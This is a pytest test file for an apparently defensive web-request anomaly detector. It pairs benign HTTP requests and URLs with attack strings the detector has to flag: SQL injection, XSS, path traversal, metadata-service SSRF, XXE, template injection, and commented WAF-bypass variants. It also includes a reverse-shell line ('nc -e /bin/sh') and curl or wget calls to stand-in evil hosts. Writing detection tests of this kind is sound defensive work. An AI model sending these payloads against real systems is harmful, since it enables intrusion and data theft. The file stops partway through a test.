def test_benign_query_with_date():
    assert is_anomalous("GET /events?date=2025-07-26", has_body=False) == False

def test_benign_query_with_pagination():
    assert is_anomalous("GET /api/v1/posts?page=2&limit=20", has_body=False) == False

def test_benign_query_with_sort():
    assert is_anomalous("GET /api/v1/users?sort=asc&field=name", has_body=False) == False

def test_benign_query_with_filter():
    assert is_anomalous("GET /products?category=electronics&brand=sony", has_body=False) == False

def test_benign_post_with_json_array():
    req = 'POST /api/v1/batch HTTP/1.1\nContent-Type: application/json\n\n[{"id": 1, "name": "item1"}, {"id": 2, "name": "item2"}]'
    assert is_anomalous(req, has_body=True) == False

def test_benign_post_with_form_data():
    req = "POST /form HTTP/1.1\nContent-Type: application/x-www-form-urlencoded\n\nname=Alice&email=alice@example.com&phone=1234567890"
    assert is_anomalous(req, has_body=True) == False

def test_benign_get_with_uuid():
    assert is_anomalous("GET /api/v1/resource/550e8400-e29b-41d4-a716-446655440000", has_body=False) == False

def test_benign_get_with_timestamp():
    assert is_anomalous("GET /logs?timestamp=2025-07-26T10:23:45Z", has_body=False) == False

def test_benign_post_with_empty_body():
    assert is_anomalous("POST /api/v1/ping HTTP/1.1\n\n{}", has_body=True) == False

def test_benign_get_with_query_array():
    assert is_anomalous("GET /api/v1/tags?tags[]=python&tags[]=coding", has_body=False) == False

def test_benign_get_with_encoded_safe_chars():
    assert is_anomalous("GET /search?q=hello%2Bworld%21", has_body=False) == False

def test_benign_post_with_xml_empty():
    req = 'POST /api/v1/xml HTTP/1.1\nContent-Type: application/xml\n\n<request></request>'
    assert is_anomalous(req, has_body=True) == False

def test_benign_get_with_long_safe_path():
    assert is_anomalous("GET /" + "a"*100 + "/index.html", has_body=False) == False

def test_benign_get_with_safe_unicode_name():
    assert is_anomalous("GET /profile?name=José", has_body=False) == False

def test_benign_get_with_safe_emoji():
    assert is_anomalous("GET /chat?msg=Hello%F0%9F%8C%8D", has_body=False) == False

def test_benign_post_with_safe_special_chars():
    req = "POST /submit\n\ncomment=Great%20job%21%20%40team"
    assert is_anomalous(req, has_body=True) == False

def test_benign_get_with_safe_query_params():
    assert is_anomalous("GET /api/v1/search?q=test&lang=en&country=US", has_body=False) == False

def test_benign_get_with_safe_path_params():
    assert is_anomalous("GET /users/12345/profile", has_body=False) == False

def test_benign_get_with_safe_file_extension():
    assert is_anomalous("GET /documents/report.pdf", has_body=False) == False

def test_benign_get_with_safe_version():
    assert is_anomalous("GET /api/v2/version", has_body=False) == False

def test_benign_post_with_safe_json():
    req = 'POST /api/v1/data HTTP/1.1\nContent-Type: application/json\n\n{"id": 123, "name": "Test User"}'
    assert is_anomalous(req, has_body=True) == False

def test_benign_get_with_safe_header():
    req = "GET / HTTP/1.1\nAccept: application/json"
    assert is_anomalous(req, has_body=False) == False

def test_benign_get_with_safe_cache_control():
    req = "GET / HTTP/1.1\nCache-Control: no-cache"
    assert is_anomalous(req, has_body=False) == False

def test_benign_get_with_safe_content_type():
    req = "GET /api/v1/data HTTP/1.1\nContent-Type: application/json"
    assert is_anomalous(req, has_body=False) == False

def test_benign_get_with_safe_language():
    req = "GET / HTTP/1.1\nAccept-Language: fr-FR,fr;q=0.9"
    assert is_anomalous(req, has_body=False) == False

def test_benign_get_with_safe_referer():
    req = "GET /page HTTP/1.1\nReferer: https://example.com"
    assert is_anomalous(req, has_body=False) == False

def test_benign_get_with_safe_cookie():
    req = "GET / HTTP/1.1\nCookie: user=alice; session=xyz123"
    assert is_anomalous(req, has_body=False) == False

def test_benign_get_with_safe_user_agent():
    req = "GET / HTTP/1.1\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
    assert is_anomalous(req, has_body=False) == False

def test_benign_get_with_safe_query_string():
    assert is_anomalous("GET /search?q=safe%20search&filter=recent", has_body=False) == False

def test_benign_post_with_safe_form():
    req = "POST /form HTTP/1.1\n\nname=John&email=john@example.com"
    assert is_anomalous(req, has_body=True) == False

def test_benign_get_with_safe_path():
    assert is_anomalous("GET /public/assets/style.css", has_body=False) == False

def test_benign_get_with_safe_api_key():
    assert is_anomalous("GET /api/v1/data?api_key=abc123", has_body=False) == False

def test_benign_get_with_safe_token():
    assert is_anomalous("GET /auth?token=xyz789", has_body=False) == False

def test_benign_post_with_safe_multipart():
    req = "POST /upload HTTP/1.1\nContent-Type: multipart/form-data; boundary=----WebKitFormBoundary\n\n------WebKitFormBoundary\nContent-Disposition: form-data; name=\"file\"; filename=\"test.txt\"\nContent-Type: text/plain\n\nHello\n------WebKitFormBoundary--"
    assert is_anomalous(req, has_body=True) == False

def test_benign_get_with_safe_long_id():
    assert is_anomalous("GET /resource/123456789012345678901234567890", has_body=False) == False

def test_benign_get_with_safe_category():
    assert is_anomalous("GET /products?category=clothing&size=M", has_body=False) == False

def test_benign_get_with_safe_pagination():
    assert is_anomalous("GET /posts?page=3&per_page=25", has_body=False) == False

def test_benign_get_with_safe_filter():
    assert is_anomalous("GET /items?status=active&sort=date", has_body=False) == False

def test_benign_post_with_safe_json_nested():
    req = 'POST /api/v1/users HTTP/1.1\nContent-Type: application/json\n\n{"user": {"name": "Alice", "details": {"age": 30, "city": "New York"}}}'
    assert is_anomalous(req, has_body=True) == False

def test_benign_get_with_safe_unicode_query():
    assert is_anomalous("GET /search?q=こんにちは", has_body=False) == False

def test_benign_get_with_safe_emoji_query():
    assert is_anomalous("GET /chat?msg=hi%F0%9F%91%8B", has_body=False) == False

def test_benign_post_with_safe_form_encoded():
    req = "POST /submit HTTP/1.1\nContent-Type: application/x-www-form-urlencoded\n\nname=Bob&age=25&city=London"
    assert is_anomalous(req, has_body=True) == False

def test_benign_get_with_safe_date_range():
    assert is_anomalous("GET /events?start=2025-07-01&end=2025-07-31", has_body=False) == False

def test_benign_get_with_safe_search_term():
    assert is_anomalous("GET /search?q=best+python+books", has_body=False) == False

def test_benign_get_with_safe_filter_params():
    assert is_anomalous("GET /products?price_min=10&price_max=100", has_body=False) == False

def test_benign_post_with_safe_xml():
    req = 'POST /api/v1/submit HTTP/1.1\nContent-Type: application/xml\n\n<request><user>Charlie</user><action>login</action></request>'
    assert is_anomalous(req, has_body=True) == False

def test_benign_get_with_safe_long_query():
    assert is_anomalous("GET /search?q=" + "test"*100 + "&page=1", has_body=False) == False

def test_benign_post_with_safe_long_form():
    req = "POST /submit\n\n" + "field=" + "value"*200
    assert is_anomalous(req, has_body=True) == False
    
    
    
def test_sql_injection_with_new_keywords():
    payloads = [
        "select%20count(*) from users",
        "select%20distinct username from users",
        "select%20limit 1 from users",
        "select%20having id=1",
        "select%20json from data",
        "select%20like '%admin%' from users"
    ]
    for payload in payloads:
        assert is_anomalous(payload, has_body=True) == True, f"Failed for payload: {payload}"

def test_nosql_injection():
    """Test NoSQL injection patterns."""
    payloads = [
        "$where: 'this.username == \"admin\"'",
        "$ne: null",
        "$gt: 0",
        "javascript: db.users.find()"
    ]
    for payload in payloads:
        assert is_anomalous(payload, has_body=True) == True, f"Failed for payload: {payload}"

def test_path_traversal_windows_paths():
    """Test new Windows path traversal patterns."""
    payloads = [
        "c:\\users\\public\\secret.txt",
        "c:\\users\\administrator\\config.ini",
        "c:\\users\\public%20documents\\data",
        "c:\\program%20files\\app\\config"
    ]
    for payload in payloads:
        assert is_anomalous(payload, has_body=True) == True, f"Failed for payload: {payload}"

def test_command_injection_new_patterns():
    """Test new command injection patterns like curl, wget."""
    payloads = [
        "curl http://evil.com",
        "wget http://malicious.com",
        "nc -e /bin/sh 127.0.0.1 4444",
        "bash -c 'whoami'"
    ]
    for payload in payloads:
        assert is_anomalous(payload, has_body=True) == True, f"Failed for payload: {payload}"

def test_xss_new_event_handlers():
    """Test new XSS event handler patterns."""
    payloads = [
        "<div onkeydown=alert(1)>",
        "<input onkeyup=malicious()>",
        "<button oncontextmenu=exploit()>",
        "<img onwheel=alert('xss')>"
    ]
    for payload in payloads:
        assert is_anomalous(payload, has_body=True) == True, f"Failed for payload: {payload}"

def test_deserialization_new_patterns():
    """Test new deserialization patterns."""
    payloads = [
        "java.io.ObjectInputStream$GetField",
        "java.io.ObjectStreamField",
        "java.io.ByteArrayInputStream",
        "yaml.unsafe_load"
    ]
    for payload in payloads:
        assert is_anomalous(payload, has_body=True) == True, f"Failed for payload: {payload}"

def test_log_injection_new_variants():
    """Test new log injection patterns."""
    payloads = [
        "admin%5Cnmalicious",
        "admin%5Crlogdata",
        "user-agent: malicious\n",
        "referer: evil.com\r"
    ]
    for payload in payloads:
        assert is_anomalous(payload, has_body=True) == True, f"Failed for payload: {payload}"

def test_ssrf_xml_wrapped():
    """Test SSRF patterns with XML wrappers."""
    payloads = [
        "<url id=\"d22hremuvalv8lc4bb0g\" type=\"url\" status=\"failed\" title=\"\" wc=\"0\">http://169.254.169.254</url>",
        "<url id=\"d22hremuvalv8lc4bb2g\" type=\"url\" status=\"failed\" title=\"\" wc=\"0\">http://169.254.169.254/latest/meta-data</url>"
    ]
    for payload in payloads:
        assert is_anomalous(payload, has_body=True) == True, f"Failed for payload: {payload}"

def test_ssrf_new_endpoints():
    """Test modern SSRF endpoints not in signatures."""
    payloads = [
        "http://169.254.169.254/latest/user-data",
        "http://[::]:80",
        "http://internal.api.local",
        "http://169.254.169.254/latest/dynamic"
    ]
    for payload in payloads:
        assert is_anomalous(payload, has_body=True) == True, f"Failed for payload: {payload}"

def test_ssi_new_patterns():
    """Test new SSI patterns."""
    payloads = [
        "<!--#printenv -->",
        "<!--#exec cgi=\"/bin/malicious.cgi\" -->",
        "<!--#if expr=\"1=1\" -->",
        "<!--#exec include virtual=\"/evil\" -->"
    ]
    for payload in payloads:
        assert is_anomalous(payload, has_body=True) == True, f"Failed for payload: {payload}"

def test_xxe_new_patterns():
    """Test new XXE patterns, including duplicates."""
    payloads = [
        "<!ELEMENT root ANY>",
        "<!ATTLIST root id CDATA>",
        "PUBLIC \"-//evil//DTD\" \"http://evil.com/dtd\"",
        "%3C%21ELEMENT%20root%20ANY%3E"
    ]
    for payload in payloads:
        assert is_anomalous(payload, has_body=True) == True, f"Failed for payload: {payload}"

def test_rce_new_obfuscated():
    """Test new obfuscated RCE patterns."""
    payloads = [
        "e_v_a_l('malicious')",
        "s_h_e_l_l_e_x_e_c('whoami')",
        "p_a_s_s_t_h_r_u('id')",
        "os.system('ls')"
    ]
    for payload in payloads:
        assert is_anomalous(payload, has_body=True) == True, f"Failed for payload: {payload}"

def test_lfi_new_patterns():
    """Test new LFI patterns, including duplicates."""
    payloads = [
        "php://stdout",
        "php://stderr",
        "/proc/self/cmdline",
        "/sys/class/net/eth0/address"
    ]
    for payload in payloads:
        assert is_anomalous(payload, has_body=True) == True, f"Failed for payload: {payload}"

def test_template_injection_new_patterns():
    """Test new template injection patterns."""
    payloads = [
        "{% for x in range(10) %}",
        "<%_for item in list %>",
        "{{config}}",
        "{{self.__dict__}}"
    ]
    for payload in payloads:
        assert is_anomalous(payload, has_body=True) == True, f"Failed for payload: {payload}"

def test_obfuscation_new_hex_patterns():
    """Test new obfuscation patterns with long hex values."""
    payloads = [
        "0x41414141",
        "0xdeadbeefdeadbeef",
        "0x1234567890abcdef1234567890abcdef"
    ]
    for payload in payloads:
        assert is_anomalous(payload, has_body=True) == True, f"Failed for payload: {payload}"

def test_benign_new_safe_patterns():
    """Test benign inputs that should not be flagged."""
    payloads = [
        "username=john.doe@example.com",
        "phone=+1234567890",
        "Content-Type: text/plain; charset=utf-8",
        "----WebKitFormBoundary12345"
    ]
    for payload in payloads:
        assert is_anomalous(payload, has_body=True) == False, f"Failed for payload: {payload}"
        
        
        
        
        
        
        
        
        
        
        
        
        
        
        
def test_windows_microsoft_services():
    """Test Windows Update and Microsoft service URLs."""
    urls = [
        "https://login.live.com/ppcrlcheck.srf",
        "http://ctldl.windowsupdate.com/msdownload/update/v3/static/trustedr/en/disallowedcertstl.cab?cc9669f26eea7c8c",
        "http://ctldl.windowsupdate.com/b9ecd6b",
        "http://www.msftncsi.com/ncsi.txt",
        "http://bg4.v4.emdl.ws.microsoft.com/emdl/c/2017/03/abm_fea843ce02f5b73bc2e211489b9fa401bb1cbdd5.cab",
        "http://ctldl.windowsupdate.com/msdownload/update/v3/static/trustedr/en/pinrulesstl.cab?8c9002456d2d087c",
        "http://bg4.v4.a.dl.ws.microsoft.com/dl/content/c/updt/2015/11/49348d38-a3cb-49d3-905d-a256e26eb0e5_1dbd9fb45fdee8f64ce011ddc329aa64514019dc.appxbundle?P1=1499430128&P2=1&P3=2",
        "http://download.windowsupdate.com/d/msdownload/update/others/2017/07/25204735_d45e060cacbc75aa3e25d6b9ef530e3ed6794b4c.cab",
        "http://download.windowsupdate.com/d/msdownload/update/others/2017/07/25206691_bb57bad295f778d7ea129ed65db31eb45015a00f.cab",
        "http://download.windowsupdate.com/c/04efca61f3205",
        "http://download.windowsupdate.com/c/0785301d",
        "http://download.windowsupdate.com/d/msdownload/update/others/2017/07/25199164_e2da9e9f64",
        "http://download.windowsupdate.com/5a88e99c3",
        "http://download.windowsupdate.com/2017/07/25200411_f9162",
        "http://au.download.windowsupdate.com/c/am_delta_e1135ea0c0494340cc778b946e602aa13d35b994.exe",
        "http://go.microsoft.com/fwlink/?LinkID=252669&clcid=0x409",
        "http://dmd.metaservices.microsoft.com/dms/metadata.svc",
        "http://packages.dmd.metaservices.microsoft.com/26e093f5aa2e.devicemetadata-ms",
        "http://go.microsoft.com/?LinkID=691053",
        "http://statsfe2.ws.microsoft.com/ReportingWebService/ReportingWebService.asmx",
        "http://go.microsoft.com/?LinkID=393639",
        "http://ds.download.windowsupdate.com/v11/2/windowsupdate/redir/v6-win7sp1-wuredir.cab?1707071208",
        "http://ctldl.windowsupdate.com/73089700b8dba8f4",
        "http://ctldl.windowsupdate.com/83636fa802b3d487",
        "http://ctldl.windowsupdate.com/306b3a647ee1872f",
        "http://ctldl.windowsupdate.com/authrootstl.cab?821d6ef0d7466b4e",
        "http://ctldl.windowsupdate.com/pinrulesstl.cab?459119632f6fdd9b",
        "http://ctldl.windowsupdate.com/pinrulesstl.cab?f476b02f2b823376",
        "http://ctldl.windowsupdate.com/pinrulesstl.cab?b490efb0f5f3b192",
        "http://au.download.windowsupdate.com/am_delta_b7945367ae5fa0f23e4cd88c013168fb61a29441.exe"
    ]
    for url in urls:
        assert is_anomalous(url, has_body=True) == False, f"Failed for benign URL: {url}"

def test_ocsp_certificate_checks():
    """Test OCSP and certificate revocation URLs."""
    urls = [
        "http://ocsp.digicert.com/",
        "http://s2.symcb.com/MFEwTzBNMEswSTAJBgUrDgMCGgUABBS56bKHAoUD%2BOyl%2B0LhPg9JxyQm4gQUf9Nlp8Ld7LvwMAnzQzn6Aq8zMTMCEH7hSm9v7%2FLTfz%2BtZU062rQ%3D",
        "http://ocsp.msocsp.com/MFQwUjBQME4wTDAJBgUrDgMCGgUABBQmECJms4f7i5EbxtN7NbzQCBwAdAQUUa8kJpz0aCJXgCYrO0ZiFXsezKUCE1oABgrODvOC6G16f8oAAQAGCs4%3D",
        "http://ocsp.msocsp.com/1zzlDAshEyreOAAAQADXPM%3D",
        "http://ocsp.msocsp.com/mhwiQh05PlSWA8AAQACaHA%3D",
        "http://ocsp2.globalsign.com/rootr3",
        "http://ocsp2.globalsign.com/gsextendvalsha2g3r3",
        "http://gv.symcd.com/",
        "http://ocsp.comodoca.com/",
        "http://ocsp.godaddy.com/",
        "http://ss.symcd.com/",
        "http://ocsp2.globalsign.com/gsorganizationvalsha2g2",
        "http://ocsp.netsolssl.com/",
        "http://ocsp.sca1b.amazontrust.com/",
        "http://ocsp2.globalsign.com/gsdomainvalsha2g2",
        "http://sg.symcd.com/",
        "http://gp.symcd.com/",
        "http://gn.symcd.com/",
        "http://tg.symcd.com/",
        "http://gs.symcd.com/",
        "http://ocsp.digicert.com/MFEwTzBNMEswSTAJBgUrDgMCGgUABBT3xL4LQLXDRDM9P665TW442vrsUQQUReuir%2FSSy4IxLVGLp6chnfNtyA8CEAQJGBtf1btmdVNDtW%2BVUAg%3D",
        "http://ocsp.digicert.com/MFEwWtgHuABBSnR4FoxLLkI7vkvsUIFlZt%2BlGH3gQUWsS5eyoKo6XqcQPAYPkt9mV1DlgCEAnmWEl7B0nUFWjWJtA%3D",
        "http://rc.symcb.com/",
        "http://gj.symcb.com/",
        "http://tj.symcb.com/",
        "http://ocsp.entrust.net/",
        "http://ocsp.verisign.com/FIA5aolVvwahu2WydRLM8c%3D",
        "http://ocsp.verisign.com/zBPQ%2D",
        "http://s2.symcb.com/ED141%2Fl2SWCyYX308B7Khio%3D",
        "http://ocsp.digicert.com/LIycRsoI3J6zPns4K1aQgAqaq%2D",
        "http://sv.symcd.com/LwJ34PIzs5%2BUGbBujN4lI%3D",
        "http://ocsp.digicert.com/tfqhLjKLEJQZPin0KCzkdAQpVYh%2C",
        "http://trustasia2-ocsp.digitalcertvalidation.com/",
        "http://dvcasha2.ocsp-certum.com/",
        "http://h.ocsp-certum.com/"
    ]
    for url in urls:
        assert is_anomalous(url, has_body=True) == False, f"Failed for benign URL: {url}"


# New Test Cases for Missing WAF Bypassing Methods

# 2. Using Different Protocols or Ports
def test_different_protocol_websocket():
    """Test WebSocket protocol for bypassing WAF."""
    assert is_anomalous("ws://example.com:8080/malicious", has_body=False) == True

def test_different_protocol_ftp():
    """Test FTP protocol for bypassing WAF."""
    assert is_anomalous("ftp://example.com/etc/passwd", has_body=False) == True

def test_unusual_port_high():
    """Test high non-standard port for bypassing WAF."""
    assert is_anomalous("http://127.0.0.1:8443/admin", has_body=False) == True

# 3. Fragmentation of Payloads
def test_fragmented_sql_injection():
    """Test fragmented SQL injection across multiple parameters."""
    payload = "GET /api?param1=SEL&param2=ECT+*+FROM+users", 
    assert is_anomalous(payload, has_body=False) == True

def test_fragmented_xss_payload():
    """Test fragmented XSS payload across multiple parameters."""
    payload = "GET /form?p1=<scri&p2=pt>alert(1)</script>", 
    assert is_anomalous(payload, has_body=False) == True

# 4. Using Whitelisted Domains or IPs
def test_whitelisted_domain_sql_injection():
    """Test SQL injection via whitelisted domain."""
    payload = "https://cdn.example.com/redirect?payload=SELECT+*+FROM+users"
    assert is_anomalous(payload, has_body=True) == True

def test_whitelisted_domain_xss():
    """Test XSS via whitelisted domain."""
    payload = "https://trusted.com/embed?p=<script>alert('xss')</script>"
    assert is_anomalous(payload, has_body=True) == True

# 5. Exploiting Application Logic
def test_application_logic_parameter_pollution():
    """Test parameter pollution with malicious payload."""
    payload = "GET /login?username=admin&username=SELECT+*+FROM+users"
    assert is_anomalous(payload, has_body=False) == True

def test_application_logic_endpoint_abuse():
    """Test abusing application-specific endpoint with malicious payload."""
    payload = "POST /api/v1/reset-password?email=admin' OR 1=1--"
    assert is_anomalous(payload, has_body=True) == True

# 7. HTTP Parameter Pollution (HPP)
def test_hpp_sql_injection():
    """Test HPP with SQL injection payload."""
    payload = "GET /api?id=1&id=SELECT+*+FROM+users"
    assert is_anomalous(payload, has_body=False) == True

def test_hpp_xss():
    """Test HPP with XSS payload."""
    payload = "GET /form?input=safe&input=<script>alert(1)</script>"
    assert is_anomalous(payload, has_body=False) == True

# 8. Protocol Violations
def test_invalid_http_method():
    """Test invalid HTTP method for bypassing WAF."""
    payload = "INVALID /api/v1/data HTTP/1.1\nHost: example.com"
    assert is_anomalous(payload, has_body=False) == True

def test_malformed_header():
    """Test malformed HTTP header for bypassing WAF."""
    payload = "GET / HTTP/1.1\nHost: example.com\nInvalid-Header: <script>alert(1)</script>"
    assert is_anomalous(payload, has_body=False) == True

def test_malformed_url():
    """Test malformed URL with malicious payload."""
    payload = "GET /%2F%2Fexample.com?payload=SELECT+*+FROM+users HTTP/1.1"
    assert is_anomalous(payload, has_body=False) == True

# 10. Slow Attacks
def test_slow_attack_sql_injection():
    """Test slow SQL injection payload (simulated as chunked)."""
    payload = "SEL ECT * F ROM us ers"  # Simulates slow delivery with spaces
    assert is_anomalous(payload, has_body=True) == True

def test_slow_attack_xss():
    """Test slow XSS payload (simulated as chunked)."""
    payload = "< s c r i p t >alert(1)< / s c r i p t >"
    assert is_anomalous(payload, has_body=True) == True






benign_requests = [

    "https://updates.example.org/update/v1.0/update.cab",
    # Valid 32-character hex hash (high entropy)
    "0x1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d",
    # Valid 40-character hex hash (high entropy)
    "0x1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f9a0b",
    # CDN URL
]
# Function to simulate is_anomalous test for verification
def test_requests():
    from src.data.process_pcap import is_anomalous  # Assumes process_pcap.py is accessible
   
    print("\nTesting attack requests (expect True):")
    for req in benign_requests:
        result = is_anomalous(req, has_body=True)
        print(f"Request: {req[:100]}... | Result: {result}")
        assert result == False, f"Benign request failed: {req}"

# Additional test cases in the format of test_slow_attack_xss
def test_benign_email():
    """Test benign email address."""
    payload = "user@example.com"
    assert is_anomalous(payload, has_body=True) == False

def test_benign_phone_number():
    """Test benign phone number."""
    payload = "+123456789012"
    assert is_anomalous(payload, has_body=True) == False

def test_benign_hex_hash():
    """Test benign high-entropy hex hash."""
    payload = "0x1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d"
    assert is_anomalous(payload, has_body=True) == False

def test_benign_cdn_url():
    """Test benign CDN URL."""
    payload = "https://static.examplecdn.com/images/logo.png"
    assert is_anomalous(payload, has_body=True) == False

def test_benign_pki_url():
    """Test benign PKI service URL."""
    payload = "https://pki.example.com/cert/download/cert.pem"
    assert is_anomalous(payload, has_body=True) == False

def test_sql_injection():
    """Test classic SQL injection payload."""
    payload = "union%20select%20username,password%20from%20users"
    assert is_anomalous(payload, has_body=True) == True

def test_obfuscated_sql():
    """Test obfuscated SQL injection payload."""
    payload = "s-e-l-e-c-t%20*%20f-r-o-m%20table"
    assert is_anomalous(payload, has_body=True) == True

def test_path_traversal():
    """Test path traversal attempt to access /etc/passwd."""
    payload = "../../etc/passwd"
    assert is_anomalous(payload, has_body=True) == True

def test_encoded_path_traversal():
    """Test encoded path traversal attempt."""
    payload = "%2e%2e%2f%2e%2e%2fetc%2fshadow"
    assert is_anomalous(payload, has_body=True) == True

def test_command_injection():
    """Test command injection with shell command."""
    payload = ";%20whoami"
    assert is_anomalous(payload, has_body=True) == True

def test_xss_script():
    """Test XSS payload with script tag."""
    payload = "<script>alert('xss')</script>"
    assert is_anomalous(payload, has_body=True) == True

def test_xxe_doctype():
    """Test XXE payload with SYSTEM entity."""
    payload = "<!DOCTYPE foo SYSTEM 'file:///etc/passwd'>"
    assert is_anomalous(payload, has_body=True) == True

def test_ssrf_metadata():
    """Test SSRF attempt to access internal metadata."""
    payload = "http://169.254.169.254/latest/meta-data"
    assert is_anomalous(payload, has_body=True) == True

def test_obfuscation_hex():
    """Test low-entropy hex obfuscation payload."""
    payload = "0x11112222333344445555666677778888"
    assert is_anomalous(payload, has_body=True) == True

def test_template_injection():
    """Test template injection payload."""
    payload = "{{7*7}}"
    assert is_anomalous(payload, has_body=True) == True

def test_rce_eval():
    """Test remote code execution with eval()."""
    payload = "eval(base64_decode('malicious_code'))"
    assert is_anomalous(payload, has_body=True) == True

def test_lfi_php_filter():
    """Test local file inclusion with php://filter."""
    payload = "php://filter/convert.base64-encode/resource=index.php"
    assert is_anomalous(payload, has_body=True) == True

def test_slow_attack_xss():
    """Test slow XSS payload (simulated as chunked)."""
    payload = "< s c r i p t >alert(1)< / s c r i p t >"
    assert is_anomalous(payload, has_body=True) == True



def test_sql_injection_1_equals_2():
    assert is_anomalous("2=2--", has_body=True) == True
    
    

def test_sql_injection_1_equals_x():
    assert is_anomalous("true=true--", has_body=True) == True
    
    
    
def test_request_id_11044_attack():
        assert is_anomalous("""GET http://localhost:8080/tienda1/publico/caracteristicas.jsp?idA=2 HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=372DDFCE584244AED285252827076DA6
Connection: close

null
""", has_body=False) == True


def test_request_id_17943_attack():
        assert is_anomalous("""GET http://localhost:8080/tienda1/publico/anadir.jsp/asf-logo-wide HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=99CF6658E563260F5D6FEB1D533EEBC4
Connection: close

null
""", has_body=False) == True

def test_request_id_721_attack():
        assert is_anomalous("""GET http://localhost:8080/tienda1/publico/anadir.jsp?id=1&nombre=Jam%F3n+Ib%E9rico&precio=85&cantidad=10&B1A=A%F1adir+al+carrito HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=57A4C321C7EC164A7810F3CC44FBF7B8
Connection: close

null
""", has_body=False) == True

def test_request_id_5016_attack():
        assert is_anomalous("""POST http://localhost:8080/tienda1/publico/entrar.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=67613B11B8602C6513137BCCE4D6E3C8
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 70

errorMsg=any%253F%250ASet-cookie%253A%2BTamper%253D5765205567234876235
""", has_body=True) == True

def test_request_id_15266_attack():
        assert is_anomalous("""POST http://localhost:8080/tienda1/publico/pagar.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=3DF263CFC246BF59B97919B52AE29CE9
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 40

modo=insertar&precio=943&B1=Confirmar%2F
""", has_body=True) == True

def test_request_id_23333_attack():
        assert is_anomalous("""GET http://localhost:8080/tienda1/publico/pagar.jsp?modo=insertar&precio=1012%27INJECTED_PARAM&B1=Pasar+por+caja HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=184451D0294C0DB2BCADBAEE5DCB0F10
Connection: close

null
""", has_body=False) == True

def test_request_id_18244_attack():
        assert is_anomalous("""GET http://localhost:8080/tienda1/publico/autenticar.jsp?modo=entrar&login=dilen&pwdA=pagaDEra&remember=off&B1=Entrar HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=F88464DC44174AF7E3C0E6A80E319687
Connection: close

null
""", has_body=False) == True

def test_request_id_19234_attack():
        assert is_anomalous("""POST http://localhost:8080/tienda1/publico/anadir.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
Accept: text/xml,application/xml,application/xhtml+xml,text/html;q=0.9,text/plain;q=0.8,image/png,*/*;q=0.5
Accept-Encoding: x-gzip, x-deflate, gzip, deflate
Accept-Charset: utf-8, utf-8;q=0.5, *;q=0.5
Accept-Language: en
Host: localhost:8080
Cookie: JSESSIONID=A8D0E5F8DC21D530E7C977F8F0F2E7A6
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 72

id=3&nombreA=Queso+Manchego&precio=39&cantidad=82&B1=A%F1adir+al+carrito
""", has_body=True) == True

def test_request_id_5962_attack():
        assert is_anomalous("""POST http://localhost:8080/tienda1/publico/registro.jsp HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Konqueror/3.5; Linux) KHTML/3.5.8 (like Gecko)
Pragma: no-cache
Cache-control: no-cache
